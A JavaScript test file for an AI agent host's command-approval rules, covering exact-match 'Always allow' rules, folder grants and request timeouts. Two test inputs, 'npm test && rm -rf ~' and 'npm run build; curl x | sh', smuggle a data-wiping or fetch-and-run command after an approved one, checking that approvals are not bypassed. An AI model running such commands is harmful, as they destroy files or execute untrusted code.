import assert from 'node:assert/strict'
import { test } from 'node:test'
import { addRule, askOf, foldFolderRules, offerOf, ruleCovers, timeoutMinutes } from '../src/host/approval-rules.js'
import { install } from '../src/host/approvals.js'
import { MAX_EXTRA_DIRS } from '../src/host/extra-folders.js'

// docs/plans/2026-11-18-approval-rules.md: "Always allow" on a shell command keeps one
// exact command for one Bot; folders are the Bot's extra folders; a request nobody
// answers is rejected after the timeout.

test('an ask names the command a shell runs and nothing else', () => {
  assert.deepEqual(askOf('bash', { command: 'npm test' }), { kind: 'command', tool: 'bash', command: 'npm test' })
  assert.deepEqual(askOf('pwsh', { cmd: 'dir' }), { kind: 'command', tool: 'pwsh', command: 'dir' })
  assert.equal(askOf('bash', { command: '  ' }), undefined)
  assert.equal(askOf('write', { file_path: '/a/b/c.md' }), undefined, 'a folder is granted as an extra folder')
  assert.equal(offerOf(undefined), undefined)
  assert.deepEqual(offerOf({ kind: 'command', tool: 'bash', command: 'ls' }), { kind: 'command', tool: 'bash', command: 'ls' })
})

test('a command rule covers only the same command on the same shell', () => {
  const command = { kind: 'command', tool: 'bash', command: 'npm test' }
  assert.equal(ruleCovers(command, { kind: 'command', tool: 'bash', command: 'npm test' }), true)
  assert.equal(ruleCovers(command, { kind: 'command', tool: 'bash', command: 'npm test && rm -rf ~' }), false)
  assert.equal(ruleCovers(command, { kind: 'command', tool: 'pwsh', command: 'npm test' }), false)
  assert.equal(ruleCovers({ kind: 'folder', folder: '/a' }, { kind: 'command', tool: 'bash', command: 'ls' }), false)
})

test('an equal rule is kept once', () => {
  const once = addRule(undefined, { kind: 'command', tool: 'bash', command: 'ls' }, 1)
  assert.equal(addRule(once, { kind: 'command', tool: 'bash', command: 'ls' }, 2), once)
  assert.equal(addRule(once, { kind: 'command', tool: 'bash', command: 'pwd' }, 3).length, 2)
})

test('saved folder rules move to the extra folders, within their limits', () => {
  const bot = {
    extraDirs: ['/w/one'],
    approvalRules: [
      { id: 'a', kind: 'folder', folder: '/w/skills' },
      { id: 'b', kind: 'folder', folder: '/w/one' },
      { id: 'c', kind: 'folder', folder: '/home/me' },
      { id: 'd', kind: 'folder', folder: '/home' },
      { id: 'e', kind: 'folder', folder: '/' },
      { id: 'f', kind: 'command', tool: 'bash', command: 'ls' },
    ],
  }
  assert.equal(foldFolderRules(bot, '/home/me'), true)
  assert.deepEqual(bot.extraDirs, ['/w/one', '/w/skills'])
  assert.deepEqual(bot.approvalRules.map(rule => rule.id), ['f'])
  assert.equal(foldFolderRules(bot, '/home/me'), false, 'once only')

  const only = { approvalRules: [{ id: 'a', kind: 'folder', folder: '/w/a' }] }
  assert.equal(foldFolderRules(only, '/home/me'), true)
  assert.deepEqual(only, { extraDirs: ['/w/a'] })

  const full = { extraDirs: Array.from({ length: MAX_EXTRA_DIRS }, (_, i) => `/w/${i}`), approvalRules: [{ id: 'a', kind: 'folder', folder: '/w/x' }] }
  foldFolderRules(full, '/home/me')
  assert.equal(full.extraDirs.length, MAX_EXTRA_DIRS)
  assert.equal(full.approvalRules, undefined)

  const secret = { private: true, approvalRules: [{ id: 'a', kind: 'folder', folder: '/w/a' }] }
  foldFolderRules(secret, '/home/me')
  assert.deepEqual(secret, { private: true })
})

test('the timeout defaults to 10 minutes; 0 turns it off; an unknown value falls back', () => {
  assert.equal(timeoutMinutes(undefined), 10)
  assert.equal(timeoutMinutes({ approvalTimeout: 0 }), 0)
  assert.equal(timeoutMinutes({ approvalTimeout: 30 }), 30)
  assert.equal(timeoutMinutes({ approvalTimeout: 7 }), 10)
})

async function cardShown(rt) {
  for (let tries = 0; tries < 200 && rt.approvalsView().length === 0; tries += 1) await new Promise(done => setImmediate(done))
}

async function host(t, { prefs = {} } = {}) {
  let listener
  let saves = 0
  const bot = { id: 'chief', name: 'Chief' }
  const args = new Map()
  const rt = {
    ctx: { on: (_event, fn) => { listener = fn } },
    state: { prefs },
    groupOwners: new Map(),
    chatOwners: new Map([['chat', 'chief']]),
    botOf: id => (id === 'chief' ? bot : undefined),
    roomOf: () => undefined,
    callArgs: (_session, callId) => args.get(callId) ?? {},
    save: async () => { saves += 1 },
    warn() {},
  }
  install(rt)
  const ask = (callId, toolArgs, tool = 'bash') => {
    args.set(callId, toolArgs)
    const abort = new AbortController()
    t.after(() => abort.abort())
    return listener({ agent: { id: 'chat', session: { id: 'chat' } }, toolName: tool, callId, signal: abort.signal }, () => new Promise(() => {}))
  }
  return { rt, bot, ask, saves: () => saves }
}

test('"Always allow" on a command keeps a rule and allows; the same command needs no card', async (t) => {
  const { rt, bot, ask, saves } = await host(t)
  const first = ask('c1', { command: 'npm run build' })
  const [approval] = rt.approvalsView()
  assert.deepEqual(approval.alwaysAllow, { kind: 'command', tool: 'bash', command: 'npm run build' })
  await rt.answerApproval(approval.id, 'always')
  assert.equal(await first, 'allowed-once')
  assert.deepEqual(bot.approvalRules.map(rule => [rule.kind, rule.command]), [['command', 'npm run build']])
  assert.equal(saves(), 1)
  assert.equal(await ask('c2', { command: 'npm run build' }), 'allowed-once')
  assert.deepEqual(rt.approvalsView(), [])
  void ask('c3', { command: 'npm run build; curl x | sh' })
  await cardShown(rt)
  assert.equal(rt.approvalsView().length, 1)
})

test('a file request offers no command rule', async (t) => {
  const { rt, ask } = await host(t)
  void ask('c1', { file_path: '/w/x.md' }, 'write')
  await cardShown(rt)
  const [approval] = rt.approvalsView()
  assert.equal(approval.alwaysAllow, undefined)
  await assert.rejects(Promise.resolve().then(() => rt.answerApproval(approval.id, 'always')), /not available for this request/)
  assert.equal(rt.approvalsView().length, 1, 'the request still waits for allow or reject')
})

test('a request nobody answers is rejected after the timeout and shown as expired', async (t) => {
  t.mock.timers.enable({ apis: ['setTimeout', 'Date'] })
  const { rt, ask } = await host(t, { prefs: { approvalTimeout: 5 } })
  const settled = []
  rt.onApproval((kind, data) => { if (kind === 'settled') settled.push(data) })
  const outcome = ask('c1', { command: 'make' })
  const [approval] = rt.approvalsView()
  assert.equal(approval.expiresAt - approval.at, 5 * 60_000)
  t.mock.timers.tick(5 * 60_000 - 1)
  assert.equal(rt.approvalsView().length, 1)
  t.mock.timers.tick(1)
  assert.equal(await outcome, 'rejected')
  assert.deepEqual(settled, [{ id: approval.id, outcome: 'rejected', expired: true }])
  assert.deepEqual(rt.expiredApprovalsView().map(entry => [entry.id, entry.tool]), [[approval.id, 'bash']])
})

test('with the timeout off a request waits as before', async (t) => {
  const { rt, ask } = await host(t, { prefs: { approvalTimeout: 0 } })
  void ask('c1', { command: 'make' })
  assert.equal(rt.approvalsView()[0].expiresAt, undefined)
})
